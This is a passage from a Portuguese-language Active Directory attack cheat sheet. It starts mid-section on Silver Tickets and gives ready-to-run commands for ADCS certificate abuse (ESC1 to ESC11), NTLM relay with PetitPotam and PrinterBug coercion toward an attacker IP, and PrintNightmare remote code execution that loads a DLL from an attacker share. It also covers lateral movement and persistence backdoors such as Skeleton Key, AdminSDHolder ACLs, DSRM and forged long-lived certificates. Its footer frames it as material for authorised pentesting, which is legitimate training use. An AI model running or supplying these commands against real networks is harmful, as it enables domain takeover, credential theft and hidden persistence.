# Silver Ticket para HOST (execução remota)
kerberos::golden /user:FakeAdmin /domain:DOMAIN.LOCAL /sid:<DOMAIN_SID> \
  /target:<SERVER_FQDN> /service:host /rc4:<COMPUTER_NTLM> /ptt

# Impacket
python3 ticketer.py -nthash <SERVICE_NTLM> -domain-sid <DOMAIN_SID> \
  -domain DOMAIN.LOCAL -spn cifs/<SERVER_FQDN> FakeAdmin
export KRB5CCNAME=FakeAdmin.ccache
python3 smbclient.py -k DOMAIN.LOCAL/FakeAdmin@<SERVER>
```

---

### ADCS Ataques (ESC1–ESC13)

#### ESC1 — Template com SAN Arbitrário

```bash
# Verificar templates ESC1 vulneráveis
certipy find -u user@domain.local -p 'pass' -dc-ip <IP_DC> -vulnerable

# Solicitar certificado com SAN do Domain Admin
certipy req -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -ca "DOMAIN-CA" -template "VulnerableTemplate" \
  -upn administrator@domain.local

# Certify (Windows)
Certify.exe request /ca:CA-SERVER\DOMAIN-CA /template:VulnerableTemplate /altname:administrator

# Usar o certificado para obter TGT
certipy auth -pfx administrator.pfx -dc-ip <IP_DC>
```

#### ESC2 — Template com Any Purpose EKU

```bash
# ESC2: Template com Any Purpose EKU ou sem EKU
# Solicitar certificado
certipy req -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -ca "DOMAIN-CA" -template "ESC2Template"

# Usar como sub-CA para emitir certificado com SAN
certipy req -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -ca "DOMAIN-CA" -template "User" \
  -pfx esc2cert.pfx -on-behalf-of "DOMAIN\\administrator"
```

#### ESC3 — Enrollment Agent

```bash
# ESC3: Template com Certificate Request Agent EKU
# Passo 1: Obter certificado de Enrollment Agent
certipy req -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -ca "DOMAIN-CA" -template "ESC3-CRA"

# Passo 2: Usar Enrollment Agent para solicitar em nome de admin
certipy req -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -ca "DOMAIN-CA" -template "ESC3-normal" \
  -on-behalf-of "DOMAIN\\administrator" -pfx esc3_agent.pfx
```

#### ESC4 — Template com Write Permissions

```bash
# ESC4: Permissão de escrita no template
# Modificar template para ter ESC1
certipy template -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -template "VulnTemplate" -save-old

# Adicionar SAN flag
certipy template -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -template "VulnTemplate" -configuration "VulnTemplate.json"

# Solicitar certificado malicioso
certipy req -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -ca "DOMAIN-CA" -template "VulnTemplate" \
  -upn administrator@domain.local

# Restaurar template (cleanup)
certipy template -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -template "VulnTemplate" -configuration "VulnTemplate.json.bak"
```

#### ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2

```bash
# ESC6: CA configurada com EDITF_ATTRIBUTESUBJECTALTNAME2
# Qualquer template permite SAN arbitrário

# Verificar flag na CA
certutil -config "CA-SERVER\DOMAIN-CA" -getreg policy\\EditFlags

# Solicitar com SAN via User template
certipy req -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -ca "DOMAIN-CA" -template "User" \
  -upn administrator@domain.local

# Certify (Windows)
Certify.exe request /ca:CA-SERVER\DOMAIN-CA /template:User /altname:administrator
```

#### ESC7 — Manage CA / Manage Certificates

```bash
# ESC7: Controle da CA (Manage CA ou Officer)
# Com Manage CA — Habilitar EDITF_ATTRIBUTESUBJECTALTNAME2
certipy ca -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -ca "DOMAIN-CA" -enable-template "SubCA"

# Passo 1: Solicitar certificado (será negado)
certipy req -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -ca "DOMAIN-CA" -template "SubCA" -upn administrator@domain.local

# Passo 2: Aprovar o request (como Officer)
certipy ca -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -ca "DOMAIN-CA" -issue-request <REQUEST_ID>

# Passo 3: Recuperar certificado aprovado
certipy req -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -ca "DOMAIN-CA" -retrieve <REQUEST_ID>
```

#### ESC8 — NTLM Relay para ADCS HTTP

```bash
# ESC8: CA com endpoint HTTP (web enrollment) sem EPA/signing

# Passo 1: Iniciar relay
python3 ntlmrelayx.py -t http://<CA_SERVER>/certsrv/certfnsh.asp \
  -smb2support --adcs --template "DomainController"

# Passo 2: Coerção de autenticação (forçar DC autenticar)
python3 PetitPotam.py -u user -p pass <ATTACKER_IP> <DC_IP>
# ou
python3 printerbug.py DOMAIN/user:pass@<DC_IP> <ATTACKER_IP>

# Passo 3: Usar certificado do DC para DCSync
certipy auth -pfx dc01.pfx -dc-ip <IP_DC>
python3 secretsdump.py -k -no-pass DOMAIN.LOCAL/'DC01$'@<DC_HOSTNAME>
```

#### ESC9 — No Security Extension

```bash
# ESC9: CT_FLAG_NO_SECURITY_EXTENSION no msPKI-Enrollment-Flag

# Prerequisito: GenericWrite sobre conta de serviço com SPN
# Mudar UPN da conta alvo
certipy account update -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -user svcaccount -upn administrator

# Solicitar certificado como svcaccount
certipy req -u svcaccount@domain.local -p 'svcpass' -dc-ip <IP_DC> \
  -ca "DOMAIN-CA" -template "ESC9Template"

# Restaurar UPN
certipy account update -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -user svcaccount -upn svcaccount@domain.local

# Autenticar com certificado (vai mapear para administrator)
certipy auth -pfx administrator.pfx -domain domain.local -dc-ip <IP_DC>
```

#### ESC11 — NTLM Relay para ICPR (RPC)

```bash
# ESC11: Relay para o endpoint RPC/DCOM da CA (sem signing)

# Verificar se DCOM está disponível sem signing
certipy find -u user@domain.local -p 'pass' -dc-ip <IP_DC> -vulnerable

# Iniciar relay via RPC
python3 ntlmrelayx.py -t rpc://<CA_SERVER> -rpc-mode ICPR \
  --adcs --template "DomainController" -smb2support

# Coerção
python3 PetitPotam.py -u user -p pass <ATTACKER_IP> <DC_IP>
```

---

### Certipy

```bash
# ══════════════════════════════════════════════════
#   CERTIPY — REFERÊNCIA COMPLETA
# ══════════════════════════════════════════════════

# Autenticar com certificado → obter TGT + hash NTLM
certipy auth -pfx administrator.pfx -dc-ip <IP_DC>
certipy auth -pfx administrator.pfx -dc-ip <IP_DC> -domain domain.local

# Solicitar certificado
certipy req -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -ca "CA-NAME" -template "Template"

# Shadow Credentials (ESC via msDS-KeyCredentialLink)
certipy shadow auto -u user@domain.local -p 'pass' -dc-ip <IP_DC> \
  -account targetuser

# Relay attack
certipy relay -ca <CA_IP> -template "DomainController"

# Forge certificado (com CA privkey)
certipy forge -ca-pfx ca.pfx -upn administrator@domain.local -subject "CN=Admin"

# Verificar certificado
certipy cert -pfx administrator.pfx -info

# Converter PEM para PFX
certipy cert -pfx administrator.pfx -export -password ""
```

---

### Certify

```powershell
# ══════════════════════════════════════════════════
#   CERTIFY — WINDOWS — REFERÊNCIA COMPLETA
# ══════════════════════════════════════════════════

# Listar CAs
Certify.exe cas

# Todos os templates
Certify.exe find

# Templates vulneráveis
Certify.exe find /vulnerable
Certify.exe find /vulnerable /currentuser

# Solicitar certificado com SAN
Certify.exe request /ca:CA-SERVER\DOMAIN-CA /template:VulnTemplate /altname:administrator

# Converter PEM para PFX (requer openssl)
openssl pkcs12 -export -in cert.pem -out cert.pfx -passout pass:

# Usar Rubeus para autenticar com o certificado
Rubeus.exe asktgt /user:administrator /certificate:cert.pfx /ptt
Rubeus.exe asktgt /user:administrator /certificate:cert.pfx /domain:DOMAIN.LOCAL /dc:<IP_DC> /ptt /nowrap
```

---

### NTLM Relay

```bash
# ══════════════════════════════════════════════════
#   NTLM RELAY ATTACKS
# ══════════════════════════════════════════════════

# Verificar hosts sem SMB Signing
nxc smb <RANGE> --gen-relay-list relaylist.txt

# Responder (capturar hashes)
python3 Responder.py -I eth0 -rdwv

# ntlmrelayx — Relay básico (SMB → SMB)
python3 ntlmrelayx.py -tf relaylist.txt -smb2support

# Relay com execução de comando
python3 ntlmrelayx.py -tf relaylist.txt -smb2support -c "net user hacker P@ss123 /add && net localgroup administrators hacker /add"

# Relay para LDAP → Dump domínio
python3 ntlmrelayx.py -t ldap://<IP_DC> --no-smb-server -smb2support --dump-laps --dump-adcs

# Relay para LDAPS → Adicionar usuário a Domain Admins
python3 ntlmrelayx.py -t ldaps://<IP_DC> -smb2support --escalate-user usuario

# Relay para ADCS (ESC8)
python3 ntlmrelayx.py -t http://<CA>/certsrv/certfnsh.asp -smb2support --adcs --template "DomainController"

# mitm6 + ntlmrelayx (IPv6 → LDAPS)
sudo python3 mitm6.py -d DOMAIN.LOCAL &
python3 ntlmrelayx.py -t ldaps://<IP_DC> -6 --add-computer HackerPC$ --delegate-access

# Coerção de autenticação — PetitPotam
python3 PetitPotam.py -u user -p pass <ATTACKER_IP> <TARGET_IP>

# Coerção — PrinterBug
python3 printerbug.py DOMAIN/user:pass@<TARGET_IP> <ATTACKER_IP>

# Coerção — DFSCoerce
python3 dfscoerce.py -u user -p pass -d DOMAIN.LOCAL <ATTACKER_IP> <TARGET_IP>
```

---

### PrintSpooler / PrintNightmare

```bash
# ══════════════════════════════════════════════════
#   PRINTNIGHTMARE (CVE-2021-1675 / CVE-2021-34527)
# ══════════════════════════════════════════════════

# Verificar se Print Spooler está ativo
nxc smb <IP> -u user -p pass -M spooler

# PrintNightmare — LPE (Local Privilege Escalation)
git clone https://github.com/calebstewart/CVE-2021-1675.git
# PowerShell (Windows)
Import-Module .\CVE-2021-1675.ps1
Invoke-Nightmare -DriverName "PrintMe" -NewUser "hacker" -NewPassword "P@ss123"

# PrintNightmare — RCE (Remote)
git clone https://github.com/cube0x0/CVE-2021-1675.git
python3 CVE-2021-1675.py DOMAIN/user:pass@<TARGET_IP> '\\<ATTACKER_IP>\share\payload.dll'

# PrinterBug / SpoolSample para coerção
SpoolSample.exe <TARGET_DC> <ATTACKER_IP>
python3 printerbug.py DOMAIN/user:pass@<TARGET_IP> <ATTACKER_IP>
```

---

### Lateral Movement

```bash
# ══════════════════════════════════════════════════
#   LATERAL MOVEMENT — TÉCNICAS
# ══════════════════════════════════════════════════

# WMI Execution
python3 wmiexec.py DOMAIN/user:pass@<IP>
python3 wmiexec.py DOMAIN/Administrator@<IP> -hashes :<NTHASH>

# PSExec
python3 psexec.py DOMAIN/user:pass@<IP>
nxc smb <IP> -u user -p pass -x "powershell -enc <BASE64>"

# DCOM Lateral Movement
python3 dcomexec.py DOMAIN/user:pass@<IP> "cmd.exe /c whoami"

# WinRM
evil-winrm -i <IP> -u user -p pass
evil-winrm -i <IP> -u user -H <NTHASH>

# SMBExec
python3 smbexec.py DOMAIN/user:pass@<IP>

# MSSQL Lateral Movement
python3 mssqlclient.py DOMAIN/user:pass@<IP>
python3 mssqlclient.py DOMAIN/user:pass@<IP> -windows-auth

# Winrs (Windows)
winrs -r:<IP> -u:<DOMAIN>\<user> -p:<pass> cmd.exe

# RDP via PTH
xfreerdp /v:<IP> /u:Administrator /pth:<NTHASH> /dynamic-resolution

# SCM (Service Control Manager)
python3 services.py DOMAIN/user:pass@<IP> list
python3 services.py DOMAIN/user:pass@<IP> create <SVC_NAME> <BINARY_PATH>
```

---

### Persistência

```bash
# ══════════════════════════════════════════════════
#   PERSISTÊNCIA — MECANISMOS
# ══════════════════════════════════════════════════

# Golden Ticket (já documentado — persiste 10+ anos)
# Silver Ticket (já documentado — por serviço)

# Skeleton Key (Mimikatz — backdoor no LSASS)
# Permite qualquer senha "mimikatz" autenticar como qualquer usuário
misc::skeleton

# AdminSDHolder — Backdoor em objetos protegidos
# Adicionar usuário ao AdminSDHolder para persistir no DA
Add-ObjectAcl -PrincipalIdentity hacker -Rights All -TargetIdentity "CN=AdminSDHolder,CN=System,DC=domain,DC=local"

# DCSync Rights (persistência silenciosa)
Add-ObjectAcl -PrincipalIdentity hacker -Rights DCSync

# SID History (movimento entre domínios)
Get-DomainUser -Identity hacker | select sidhistory
Set-DomainObject -Identity hacker -Set @{'sidhistory'='<DA_SID>'}

# Certificado de longa duração (via ESC1 / Forge)
certipy forge -ca-pfx ca.pfx -upn administrator@domain.local \
  -subject "CN=Admin" -not-after "2099-01-01"

# Shadow Credentials (msDS-KeyCredentialLink)
python3 pywhisker.py -d domain.local -u user -p pass \
  --target adminuser --action add --filename shadow_creds

# Machine Account Persistence
python3 addcomputer.py DOMAIN.LOCAL/user:pass -computer-name 'EVILPC$' -computer-pass 'P@ss123'

# DSRM Password (backdoor no DC)
# Habilitar acesso DSRM via rede
New-ItemProperty "HKLM:\System\CurrentControlSet\Control\Lsa\" -Name "DsrmAdminLogonBehavior" -Value 2

# Group Policy — Startup Script
# Via PowerView
New-GPO -Name "PersistGPO" | New-GPLink -Target "DC=domain,DC=local"
```

---

## 🔗 REPOSITÓRIOS DE REFERÊNCIA

```
BloodHound          → https://github.com/SpecterOps/BloodHound
Impacket            → https://github.com/fortra/impacket
CrackMapExec        → https://github.com/mpgn/CrackMapExec
NetExec             → https://github.com/Pennyw0rth/NetExec
Certipy             → https://github.com/ly4k/Certipy
Certify             → https://github.com/GhostPack/Certify
Rubeus              → https://github.com/GhostPack/Rubeus
PowerSploit         → https://github.com/PowerShellMafia/PowerSploit
Kerbrute            → https://github.com/ropnop/kerbrute
Responder           → https://github.com/lgandx/Responder
mitm6               → https://github.com/dirkjanm/mitm6
PKINITtools         → https://github.com/dirkjanm/PKINITtools
pywhisker           → https://github.com/ShutdownRepo/pywhisker
bloodyAD            → https://github.com/CravateRouge/bloodyAD
enum4linux-ng       → https://github.com/cddmp/enum4linux-ng
ADSearch            → https://github.com/tomcarver16/ADSearch
PetitPotam          → https://github.com/topotam/PetitPotam
PassTheCert         → https://github.com/AlmondOffSec/PassTheCert
SecLists            → https://github.com/danielmiessler/SecLists
```

---

## 📚 REFERÊNCIAS ADCS

```
SpecterOps Whitepaper → https://specterops.io/assets/resources/Certified_Pre-Owned.pdf
ESC1-ESC8 Original    → https://posts.specterops.io/certified-pre-owned-d95910965cd2
Certipy Blog (ESC9+)  → https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-ui-868d335b4EB
ADCS Attack Paths     → https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/ad-certificates
```

---

*Mantido para fins educacionais e testes de penetração autorizados.*  
*Sempre obtenha permissão por escrito antes de realizar qualquer teste.*
